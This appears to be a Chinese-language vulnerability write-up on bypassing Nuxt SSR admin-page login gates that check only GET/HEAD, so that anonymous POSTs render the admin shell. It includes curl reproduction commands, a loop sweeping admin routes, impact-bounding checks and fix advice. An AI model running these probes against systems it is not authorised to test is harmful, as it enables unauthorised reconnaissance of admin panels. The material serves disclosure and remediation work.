# Nuxt SSR 后台页面门控「只挡 GET/HEAD」→ 非 GET 匿名渲染后台壳

## 原理

Nuxt SSR 后台在 `server middleware` / route middleware 里做登录校验，常见写法是只针对导航请求：

```ts
// 典型脆弱实现
if (event.method === 'GET' || event.method === 'HEAD') {
  if (!session) return sendRedirect(event, '/login')
}
```

于是**同一路径换方法**就跳过了整段门控，请求落到 SSR renderer，正常渲染页面。

服务端的 API 层（`/api/v1/*`）通常有独立鉴权（session 校验），因此绕过只覆盖「页面壳」，
拿不到已认证数据 —— 影响是**未认证进入并枚举内部管理台界面**（功能面、路由结构、UI 文案）。

## 复现步骤（零凭据）

### 0) 识别

- 响应头 `x-powered-by: Nuxt`
- HTML 中 `<script type="application/json" id="__NUXT_DATA__">`
- 后台页面 GET 被 302 或 meta-refresh 到 `/login`

```
H='https://<ADMIN_HOST>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
```

### 1) 基线：GET 被门控

```bash
curl -sk --noproxy '*' --http2 -A "$UA" -D - -o /dev/null "$H/information"
```

期望：

```http
HTTP/2 302
location: /login
```

（也有实现回 `200` + `<meta http-equiv="refresh" content="0; url=/login">` 的 92 字节小页，同样是门控。）

### 2) 换方法：POST 直接渲染

```bash
curl -sk --noproxy '*' --http2 -A "$UA" -D - \
     -X POST "$H/information" -H 'Content-Length: 0' -o post_info.html
```

期望：

```http
HTTP/2 200
content-type: text/html;charset=utf-8
x-powered-by: Nuxt
```

```html
<title>综合信息 · <产品名></title>
...
<!-- 后台左侧导航：运行诊断 / 账号监控 / 系统设置 / 模型配置 / 快讯工作空间 / 发布配置 -->
```

### 3) 横扫所有后台页面路由

```bash
for p in feed dedup-settings editorial-settings generation-settings \
         model-settings publication-settings system-settings x-accounts information; do
  printf '%-24s ' "$p"
  curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
       -X POST "$H/$p"
done
```

判据：**逐条 200 且 body 数千至万字节**。`PUT / PATCH / DELETE / OPTIONS` 同样可以试，
取决于框架对未声明方法的处理（Nuxt/h3 默认不限制方法）。

### 4) 界定影响上限（必做）

```bash
curl -sk --noproxy '*' -i "$H/api/v1/information"
```

期望数据接口仍拦截：

```json
HTTP/2 401
{"error":{"code":"ADMIN_SESSION_REQUIRED","message":"登录已失效或操作身份无效，请重新登录","retryable":false},"requestId":"..."}
```

再确认 SSR 载荷为空：

```bash
sed -n 's/.*id="__NUXT_DATA__"[^>]*>\(.*\)<\/script>.*/\1/p' post_info.html
```

```json
[["ShallowReactive",1],{"data":2,"state":4,"once":6,"_errors":7,"serverRendered":9,"path":10},
 ["ShallowReactive",3],{},...,{"admin-session":-1},true,"/information"]
```

`data` 为空 + `admin-session: -1` ⇒ 只拿到 UI 壳，未取到已认证数据。

### 5) 负控：排除「通配 200」

```bash
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' -X POST "$H/zzz-not-a-route"
```

期望 404，或 fail-closed 类响应（如 `503 ADMIN_AUTH_NOT_CONFIGURED`）。
如果这条也 200，说明打到了全站兜底页，前面的 200 不能作为绕过证据。

## 判据总结

| 观测 | 含义 |
|---|---|
| GET 302 → /login | 页面门控存在 |
| POST 同路径 200 + SSR 后台 HTML | 门控方法覆盖不全，绕过成立 |
| 多路由 POST 全 200 | 系统性问题，非单页面 |
| `/api/v1/*` 仍 401 | 影响上限 = UI 壳，不泄露数据 |
| `__NUXT_DATA__.data` 为空 | 同上，佐证未取到数据 |
| 未知路径 POST 非 200 | 负控通过，排除通配 |

## 修复建议（给报告用）

- 门控应基于 `event.path` 而非 `event.method` 判断；或先拦后放：默认拒绝、显式白名单放行。
- 在 CDN / Workers 层同步限方法（后台域只放 GET/POST 到明确端点）。
- 页面与数据接口共用同一 session 中间件，避免「壳放过、数据拦住」的分裂。

## 常见失败原因

1. 走了本机代理 —— 状态码/体积漂移，一律 `--noproxy '*'`。
2. 服务端按方法返回 `405 + Allow:` —— 门控在边缘层，本姿势无效。
3. 200 但 body 是 SPA fallback（首页/空 `<div id="app">`）—— 该路由不存在或未 SSR，换真实后台路由。
4. 200 但只有几百字节 —— 那是 meta-refresh 门控页本身，不是绕过。
5. middleware 写成「非白名单方法一律拦」—— 本手法不适用，转 CSRF / 越权 / 接口鉴权方向。
